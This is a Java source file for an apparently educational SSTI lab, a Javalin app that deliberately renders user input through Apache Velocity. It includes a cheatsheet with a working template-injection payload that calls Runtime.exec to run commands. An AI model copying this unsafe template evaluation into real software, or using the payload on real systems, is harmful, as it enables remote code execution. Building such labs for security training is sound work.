package lab;

import io.javalin.Javalin;
import org.apache.velocity.VelocityContext;
import org.apache.velocity.app.VelocityEngine;

import java.io.StringWriter;

public class App {
    static final String TITLE = "SSTI Lab — Velocity (Java / Javalin)";
    static final String PROBE = "$x.class.forName('java.lang.Runtime')";
    static final String CHEATSHEET =
        "Probe:   ${7*7}  -> 49\n" +
        "         #set($x=7*7)$x  -> 49\n" +
        "Execute: #set($rt=$x.class.forName('java.lang.Runtime').getMethod('exec'," +
                 "$x.class.forName('java.lang.String')).invoke($x.class.forName('java.lang.Runtime').getMethod('getRuntime').invoke(null),'id'))" +
                 "#set($input=$rt.text)$input\n" +
        "         (requires ClassTool)\n" +
        "Dump:    $context.keys";

    public static void main(String[] args) throws Exception {
        VelocityEngine ve = new VelocityEngine();
        ve.init();

        var app = Javalin.create().start(8080);

        app.get("/", ctx -> ctx.html(page("${7*7}", "")));
        app.post("/", ctx -> {
            String payload = ctx.formParam("payload");
            if (payload == null) payload = "";
            String block;
            try {
                VelocityContext vc = new VelocityContext();
                StringWriter out = new StringWriter();
                ve.evaluate(vc, out, "ssti", payload);
                block = "<h2>Result</h2><pre>" + esc(out.toString()) + "</pre>";
            } catch (Exception e) {
                block = "<h2>Error</h2><pre>" + esc(e.getMessage()) + "</pre>";
            }
            ctx.html(page(payload, block));
        });
    }

    static String page(String payload, String resultBlock) {
        return String.format("""
<!DOCTYPE html>
<html><head><title>%s</title></head><body>
<h1>%s</h1>
<form method="POST" action="/">
  <textarea name="payload" rows="6" cols="80">%s</textarea><br><br>
  <input type="submit" value="Render">
</form>
%s
<hr><h2>Cheatsheet</h2><pre>%s</pre>
</body></html>""", TITLE, TITLE, esc(payload), resultBlock, esc(CHEATSHEET));
    }

    static String esc(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;")
                .replace(">", "&gt;").replace("\"", "&quot;");
    }
}
